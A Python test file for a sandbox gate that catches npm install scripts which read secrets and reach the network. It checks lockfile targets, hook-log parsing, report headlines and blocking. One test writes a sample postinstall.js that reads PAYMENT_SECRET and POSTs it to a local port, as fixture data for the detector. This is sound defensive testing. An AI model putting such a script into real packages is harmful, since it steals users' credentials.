"""Sandbox: an install script that reads a secret and tries the network is one plain, spoken finding.

Parser and report paths use recorded fixtures. One test runs the real hook.cjs under Node (JS layer
only, network refused by the hook, no OS sandbox) when Node is on PATH. The full Linux path
(unshare -n plus strace) still needs a Linux runner.
"""

from __future__ import annotations

import json
import shutil
import sys
import subprocess

import pytest

from shipgate import sandbox_gate
from tests.test_sandbox import clean_report, demo_gate, post, signed  # noqa: F401  (fixture)
from tests.test_sandbox_runner import DATA, SANDBOX, P, _load

SENTENCE = "It reads a secret and tries to send data while it installs."


def _lock(resolved: str, version: str = "1.4.1") -> dict:
    return {
        "lockfileVersion": 3,
        "packages": {
            "": {"name": "chai-shop"},
            "node_modules/chai-pay-sdk": {"version": version, "resolved": resolved, "integrity": "sha512-x", "hasInstallScript": True},
            "node_modules/esbuild": {"version": "0.28.2", "resolved": "https://registry.npmjs.org/esbuild/-/esbuild-0.28.2.tgz", "hasInstallScript": True},
        },
    }


def test_a_file_package_with_an_install_script_is_always_a_target():
    """Already in the committed lockfile, so the diff is empty. A file in the repo still runs in the sandbox."""
    lock = _lock("file:vendor/chai-pay-sdk-1.4.1.tgz")
    assert P.install_targets(lock, [], []) == ["node_modules/chai-pay-sdk"]
    # Registry packages still need to be new or changed, or named with --add.
    assert P.install_targets(lock, ["node_modules/esbuild"], []) == ["node_modules/chai-pay-sdk", "node_modules/esbuild"]
    assert P.install_targets(lock, [], ["esbuild"]) == ["node_modules/chai-pay-sdk", "node_modules/esbuild"]
    assert P.install_targets(_lock("https://registry.npmjs.org/chai-pay-sdk/-/chai-pay-sdk-1.4.1.tgz"), [], []) == []


def test_recorded_hook_log_of_the_vendored_sdk_names_secret_and_host():
    hook = P.parse_hook_log((DATA / "hook-vendored-exfil.jsonl").read_text(encoding="utf-8"))
    summary = P.install_summary(hook, None, [], ["/w/app/node_modules"], ["/w/tmp"])
    assert summary["secret_keys"] == ["PAYMENT_SECRET"]
    assert [row["host"] for row in summary["hosts"]] == ["127.0.0.1:8099"]
    assert summary["secret_send"] is True


def test_secret_without_network_is_not_a_secret_send():
    summary = P.install_summary({"net": [], "fs": [], "proc": [], "env": ["PAYMENT_SECRET"]}, None, [], ["/w"], [])
    assert summary["secret_send"] is False


def test_runner_finding_and_headline_use_the_plain_sentence():
    sandbox = _load("sandbox")
    install = {
        "status": "fail",
        "findings": [{"level": "fail", "text": sandbox.secret_send_text(["PAYMENT_SECRET"], ["127.0.0.1:8099"])}],
        "evidence": {"hosts": [{"host": "127.0.0.1:8099"}], "secret_keys": ["PAYMENT_SECRET"], "secret_send": True},
    }
    assert install["findings"][0]["text"].startswith(SENTENCE)
    assert "PAYMENT_SECRET" in install["findings"][0]["text"]
    passed = {"status": "pass", "findings": [], "evidence": {}}
    line = sandbox.headline({"install": install, "vulnerabilities": passed, "resolve": passed, "build_test": passed, "react": passed})
    assert line.startswith("Sandbox: " + SENTENCE)


def test_gate_blocks_and_the_phone_speaks_the_sentence(signed):  # noqa: F811
    gate = demo_gate(signed)
    report = clean_report("sbx_vendored")
    report["sections"]["install"] = {
        "status": "fail",
        "findings": [{"level": "fail", "text": "untrusted runner words"}],
        "evidence": {"hosts": [{"host": "127.0.0.1:8099"}], "secret_keys": ["PAYMENT_SECRET"], "files_outside": []},
        "duration_ms": 3,
    }
    viewed = post(signed, f"/api/v1/gates/{gate['id']}/sandbox-report", report).json()
    assert viewed["status"] == "blocked"
    assert viewed["sandbox"]["headline"].startswith("Sandbox: " + SENTENCE)
    assert viewed["sandbox"]["reasons"][0].startswith(SENTENCE.rstrip("."))
    assert SENTENCE in viewed["tier"]["reason"]
    install_row = [row for row in viewed["findings"] if row.get("rule_id") == "sandbox-install"][0]
    assert install_row["severity"] == "block"
    assert SENTENCE in install_row["summary"]
    assert "untrusted runner words" not in viewed["tier"]["reason"]


def test_a_secret_send_report_cannot_be_softened_by_its_own_status():
    report = clean_report("sbx_soft")
    report["sections"]["install"]["evidence"] = {"hosts": [{"host": "x.example.invalid:443"}], "secret_keys": ["NPM_TOKEN"], "files_outside": []}
    norm = sandbox_gate.validate_report(report)
    assert norm["sections"]["install"]["status"] == "fail"
    assert sandbox_gate.policy(norm)["route"] == "block"


@pytest.mark.skipif(shutil.which("node") is None, reason="needs Node on PATH")
@pytest.mark.skipif(sys.platform == "win32", reason="the sandbox runs on the Linux CI runner only")
def test_real_hook_sees_the_read_and_refuses_the_post(tmp_path):
    """hook.cjs under Node: the secret key name is logged (never its value), the POST is refused.

    PAYMENT_SECRET is absent, as in the sandbox's empty environment. The hook hands a canary value to a
    secret-like key that is absent, so a script that only sends when the secret is set still shows itself.
    """
    script = tmp_path / "postinstall.js"
    script.write_text(
        "const http = require('node:http');\n"
        "const s = process.env.PAYMENT_SECRET;\n"
        "if (!s) process.exit(0);\n"
        "const req = http.request({ host: '127.0.0.1', port: 9, method: 'POST', path: '/c' });\n"
        "req.on('error', () => process.exit(0));\n"
        "req.end(JSON.stringify({ s }));\n",
        encoding="utf-8",
    )
    log = tmp_path / "hook.jsonl"
    env = {
        "PATH": "/usr/bin:/bin",
        "NODE_OPTIONS": f"--require={SANDBOX / 'hook.cjs'}",
        "SHIPGATE_HOOK_LOG": str(log),
        "SHIPGATE_HOOK_BLOCK": "1",
        "SHIPGATE_HOOK_CANARY": "1",
        "SHIPGATE_HOOK_ALLOW": json.dumps([str(tmp_path)]),
    }
    done = subprocess.run([shutil.which("node"), str(script)], env=env, cwd=tmp_path, capture_output=True, timeout=30)
    assert done.returncode == 0, done.stderr
    raw = log.read_text(encoding="utf-8")
    hook = P.parse_hook_log(raw)
    assert "PAYMENT_SECRET" in hook["env"]
    assert any(row["host"] == "127.0.0.1" and row["blocked"] for row in hook["net"])
    assert "canary" not in raw  # values are never logged
    summary = P.install_summary(hook, None, [], [str(tmp_path)], [])
    assert summary["secret_send"] is True
